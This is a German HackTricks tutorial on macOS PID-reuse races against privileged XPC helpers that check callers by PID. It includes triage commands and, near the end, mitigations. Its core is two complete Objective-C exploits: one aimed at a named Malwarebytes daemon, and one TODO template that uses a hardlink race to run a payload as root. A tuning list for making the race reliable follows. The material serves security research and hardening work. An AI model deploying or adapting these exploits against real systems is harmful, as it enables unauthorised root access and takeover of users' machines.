# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOS-PID-Wiederverwendung

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID-Wiederverwendung

Wenn ein macOS-**XPC-Dienst** einen Aufrufer authentifiziert, indem er dessen **PID** ermittelt, statt an die empfangene Nachricht gebundene Anmeldedaten zu verwenden, ist er möglicherweise für einen PID-Wiederverwendungsangriff anfällig. Der praktisch nutzbare Ansatz besteht nicht darin, darauf zu warten, dass der PID-Namensraum überläuft: Der Angreifer sendet eine XPC-Anfrage und ruft sofort **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** mit `POSIX_SPAWN_SETEXEC` auf, wodurch das Prozessabbild des Angreifers durch ein **zulässiges Binärprogramm ersetzt wird, während die PID erhalten bleibt**.<sup>[[1]](#references)[[2]](#references)</sup>

Wenn der Server die Anfrage aus der Warteschlange abruft und erst danach diese numerische PID einem laufenden Prozess zuordnet, um Code-Signatur, Berechtigungen, Pfad oder übergeordneten Prozess zu überprüfen, sieht er das Ersatzprogramm statt des Prozesses, der die Nachricht gesendet hat. `POSIX_SPAWN_START_SUSPENDED` hält das vertrauenswürdige Ersatzprogramm am Leben und in einem stabilen Zustand, während der Server die Prüfung durchführt.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Was tatsächlich einem Race unterliegt

Die anfällige Abfolge ist ein **TOCTOU-Problem bei der Nachrichtenidentität**, nicht einfach „PIDs können sich wiederholen“:<sup>[[1]](#references)[[2]](#references)</sup>

1. Ein Angreiferprozess stellt eine XPC-Verbindung her oder setzt sie fort und reiht die privilegierte Anfrage ein.
2. Bevor der Dienst die PID der Verbindung in eine `SecCodeRef` oder ein anderes Prozessobjekt umwandelt, überlagert der Angreifer denselben Prozess mithilfe von `POSIX_SPAWN_SETEXEC` mit einer genehmigten ausführbaren Datei.
3. Der Dienst überprüft das genehmigte Abbild, das aktuell dieser PID zugeordnet ist, und führt anschließend die bereits eingereihte, vom Angreifer kontrollierte Anfrage aus.

Jede Überbrückung über eine PID in einem Autorisierungsdatenfluss ist verdächtig: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` oder `audit_token_to_pid`, gefolgt von `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` oder einem benutzerdefinierten Signaturprüfer. Eine PID, die nur für die Protokollierung verwendet wird, reicht nicht aus; vergewissern Sie sich, dass sie in die Zulassungs-/Ablehnungsentscheidung einfließt. Untersuchen Sie auch Fehlerpfade: Wird zunächst versucht, den Audit-Token auszuwerten, dann aber bei einem Fehler **auf die PID zurückgegriffen** , entsteht dasselbe Race erneut. Dieses Rückfallmuster wurde in einer Analyse der privilegierten XPC-Dienste von Intego aus dem Jahr 2026 beschrieben.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Schnelle statische und dynamische Analyse

Beginnen Sie beim Verbindungs-Handler und verfolgen Sie jeden PID-erzeugenden Aufruf bis zu Code-Signatur-, Berechtigungs-, ausführbare-Pfad- oder Versionsprüfungen. Diese Befehle ermöglichen eine schnelle erste Prüfung eines verdächtigen Hilfsprogramms; auch in gestrippte Binärdateien sind häufig importierte Symbole, Objective-C-Selektoren oder Diagnosezeichenfolgen eingebunden:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Setzen Sie bei einem kontrollierten Test Haltepunkte oder Hooks sowohl an der PID-Quelle als auch an ihrem Prüfer. Ein Treffer bei `xpc_connection_get_pid` oder `-processIdentifier` ist nur ein erster Hinweis; aussagekräftig ist eine spätere Abfrage derselben **Ganzzahl** , nachdem die Anfrage empfangen wurde. Mit Frida lassen sich zusätzlich der anwendungsspezifische Prüfer und der privilegierte Selektor überwachen, um festzustellen, ob der Selektor ausgeführt wird, wenn der PID-Race-Angriff erfolgreich ist.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Exploit-Beispiel

Wenn Sie die Funktion **`shouldAcceptNewConnection`** oder eine von ihr aufgerufene Funktion finden, die **aufruft** **`processIdentifier`** und nicht **`auditToken`** aufruft. Das bedeutet höchstwahrscheinlich, dass sie **die PID des Prozesses überprüft** und nicht das Audit-Token.\
Wie zum Beispiel in diesem Bild (aus der Referenz):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Sehen Sie sich dieses Exploit-Beispiel an (ebenfalls aus der Referenz), um die beiden Teile des Exploits zu sehen:<sup>[[1]](#references)</sup>

- Eines, das **mehrere Forks erzeugt**
- **Jeder Fork** **sendet** die **Nutzlast** an den XPC-Dienst und führt unmittelbar nach dem Senden der Nachricht **`posix_spawn`** aus.

> [!CAUTION]
> Wenn Sie mit `fork()` aus einem Objective-C-Prozess heraus einen Race auslösen, starten Sie den Exploit mit exportierter Variable `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` oder betten Sie den Marker `__objc_fork_ok` ein:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Erste Option: **`NSTasks`** verwenden und Argumente zum Starten der Kindprozesse für den Exploit der Race Condition übergeben

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Dieses Beispiel verwendet ein direktes **`fork`** , um **Kindprozesse zu starten, die die PID-Race-Condition ausnutzen** , und anschließend **eine weitere Race Condition über einen Hardlink:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Die Race Condition reproduzierbar machen

Die folgenden Stellschrauben finden sich regelmäßig bei funktionierenden Exploits zur PID-Wiederverwendung und aktuellen Tests privilegierter Hilfsprogramme:<sup>[[1]](#references)[[3]](#references)</sup>

- Senden Sie die Anfrage und rufen Sie sofort `posix_spawn` auf; warten Sie **nicht** auf die Antwort. Die Anfrage muss bereits in der Warteschlange liegen, während die PID-Abfrage des Servers nach dem Austausch des Images erfolgt.
- Verwenden Sie `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED` gemeinsam. Das erste Flag bewahrt die PID des konkurrierenden Prozesses; das zweite verhindert, dass das legitime Ziel vor der Validierung beendet wird oder seinen Zustand ändert.
- Verwenden Sie mehrere kurzlebige konkurrierende Prozesse und wiederholen Sie die vollständige Abfolge aus Verbindung, Anfrage und Exec. Die optimale Anzahl hängt vom Ziel ab; zu viele Kindprozesse können den Dienst verlangsamen und das Zeitfenster verkleinern.
- Der Ersatz muss die **vollständige** Anforderung des Servers erfüllen. Verwenden Sie nach Möglichkeit die legitime Client-Binärdatei wieder und prüfen Sie zuerst deren designierte Anforderung mit `codesign -d -r- "/path/to/client.app"`.
- Rufen Sie zunächst einen harmlosen exportierten Selektor oder eine schreibgeschützte Methode auf. So lässt sich unterscheiden, ob die Authentifizierung erfolgreich umgangen wurde und ob anschließend eine privilegierte Funktion ausgenutzt werden kann.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Die PID-Brücke vermeiden

Unter macOS 13+ stellt Foundation `-[NSXPCConnection setCodeSigningRequirement:]` bereit. Legen Sie die Peer-Anforderung genau einmal und **vor** `resume` fest; fehlerhafte Anforderungszeichenfolgen lösen eine Ausnahme (oder einen Swift-Fatal-Error) aus, und eine Nachricht von einem Peer, der die Anforderung nicht erfüllt, macht die Verbindung ungültig. Damit kann XPC die Code-Identität des Peers durchsetzen, ohne dass Anwendungscode eine PID ermitteln muss.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

Für die moderne Low-Level-Listener-API unter macOS 26+ legt `xpc_listener_set_peer_requirement` eine validierte `xpc_peer_requirement_t` fest, solange der Listener inaktiv ist. XPC verwirft Anfragen, die diese Anforderung nicht erfüllen; von diesem Listener erstellte Peer-Sitzungen **übernehmen sie nicht** . Legen Sie daher auch eine geeignete Sitzungsanforderung fest, wenn diese Sitzungen privilegierte Vorgänge autorisieren.<sup>[[7]](#references)</sup>

> [!WARNING]
> Versuchen Sie nicht, dies zu „beheben“, indem Sie ein Audit-Token kopieren und es dann für die eigentliche `SecCode`-Abfrage wieder in eine PID umwandeln. Behalten Sie die aus dem Audit-Token abgeleitete Identität bis zur Autorisierungsentscheidung bei oder verwenden Sie durchgängig eine XPC-API für Peer-Anforderungen.<sup>[[2]](#references)[[6]](#references)</sup> Die verbindungsweiten Audit-Token-APIs weisen außerdem eine eigene Klasse von Race Conditions auf, beschrieben unter [macOS-Angriff auf xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Weitere Beispiele

- [**Intego X9: Warum Ihr macOS-Antivirenprogramm PIDs nicht vertrauen sollte**](https://blog.quarkslab.com/intego_lpe_macos_2.html) – LPE gegen den privilegierten Helfer eines Antivirenprogramms, der Clients anhand ihrer PID authentifizierte.<sup>[[3]](#references)</sup>
- [**Ausnutzen des GOG-Galaxy-XPC-Dienstes zur Rechteausweitung unter macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe Reborn (Teil II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [XPC-Exploits lernen – Teil 2: Sag Nein zur PID!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Vertraue der PID nicht! Geschichten über einen einfachen Logikfehler und wo man ihn findet – Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: Warum Ihr macOS-Antivirenprogramm PIDs nicht vertrauen sollte](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Ausnutzen des GOG-Galaxy-XPC-Dienstes zur Rechteausweitung unter macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe Reborn (Teil II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer – `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer – `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
